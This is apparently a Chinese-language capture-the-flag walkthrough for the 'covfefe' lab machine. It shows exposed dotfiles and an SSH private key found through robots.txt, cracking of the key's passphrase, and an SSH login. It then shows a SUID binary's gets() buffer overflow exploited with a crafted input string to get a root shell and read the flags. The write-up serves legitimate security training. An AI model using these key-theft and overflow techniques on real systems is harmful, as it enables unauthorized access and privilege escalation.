# covfefe

重点考察ssh知识,堆栈溢出提权

ip`192.168.164.165`

端口

22ssh 80http 31337http

[http://192.168.164.165:31337/robots.txt](http://192.168.164.165:31337/robots.txt)

```
User-agent: *
Disallow: /.bashrc
Disallow: /.profile
Disallow: /taxes
```

[http://192.168.164.165:31337/taxes/](http://192.168.164.165:31337/taxes/)

`Good job! Here is a flag: flag1{make_america_great_again}`

80端口扫描未得路径

重点应该在31337下

扫出一堆和ssh有关的

```
[10:30:06] 200 -    3KB - /.bashrc
[10:30:06] 200 -  220B  - /.bash_logout
[10:30:06] 200 -   19B  - /.bash_history
[10:30:10] 200 -  675B  - /.profile
[10:30:11] 200 -   43B  - /.ssh
[10:30:11] 200 -  395B  - /.ssh/authorized_keys
[10:30:11] 200 -    2KB - /.ssh/id_rsa
[10:30:11] 200 -  395B  - /.ssh/id_rsa.pub
[10:30:49] 200 -   70B  - /robots.txt
```

```
ssh -i ./id_rsa simon@ip
```

下载下来的私钥权限太低，所有人都可以看，会警告

![](../../assets/1784776244194-283c7948-0066-4cdf-b64-cb526b5d.png)

修复权限为600 （rw）

![](../../assets/1784776276671-b493adb4-fb2c-4294-bb9-a9fee19b.png)

再次尝试登录，发现有私钥有密码

先转换私钥格式，再爆破

![](../../assets/1784776429050-84f71255-3ac5-4e58-9b9-ec802c7d.png)

得到密码后登录simon(看其他两个文件知道是simon用户)

`starwars`

`ssh -i ./id_rsa`

# 溢出提权

在/root下发现`flag.txt`和一个c语言文件，flag无权限读，看c文件得到flag2

```
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

// You're getting close! Here's another flag:
// flag2{use_the_source_luke}

int main(int argc, char *argv[]) {
    char program[] = "/usr/local/sbin/message";
    char buf[20];
    char authorized[] = "Simon";

    printf("What is your name?\n");
    gets(buf);

    // Only compare first five chars to save precious cycles:
    if (!strncmp(authorized, buf, 5)) {
        printf("Hello %s! Here is your message:\n\n", buf);
        // This is safe as the user can't mess with the binary location:
        execve(program, NULL, NULL);
    } else {
        printf("Sorry %s, you're not %s! The Internet Police have been informed of this violation.\n", buf, authorized);
        exit(EXIT_FAILURE);
    }

}
```

```
程序功能
    提示用户输入姓名。
    使用 gets(buf) 读取输入，存入 buf[20]。
    用 strncmp(authorized, buf, 5) 比较输入的前5个字符是否等于 "Simon"。
    若匹配，则打印欢迎信息并执行外部程序 /usr/local/sbin/message（通过 execve）。
    否则报错并退出。
    
buf 只有 20 字节，但 gets() 不限制输入长度，可读取任意长字符串。

C语言标准库规定，strncmp 的返回值含义如下：
    返回 0：表示两个字符串前 n 个字符完全相等（即匹配成功）。
    返回 > 0（正数）：表示第一个不匹配的字符，在 authorized 中大于 buf 中的（通常意味着 buf 的字典序更小）。
    返回 < 0（负数）：表示第一个不匹配的字符，在 authorized 中小于 buf 中的。
```

![](../../assets/1784798939850-c841fc74-58bd-4009-bc3-a0ea9560.png)

`find / -perm /u=s 2>/dev/null`发现read_message有s位权限

运行

构造字符串`Simon123456789012345/bin/sh`

cat flag文件

`flag3{das_bof_meister}`
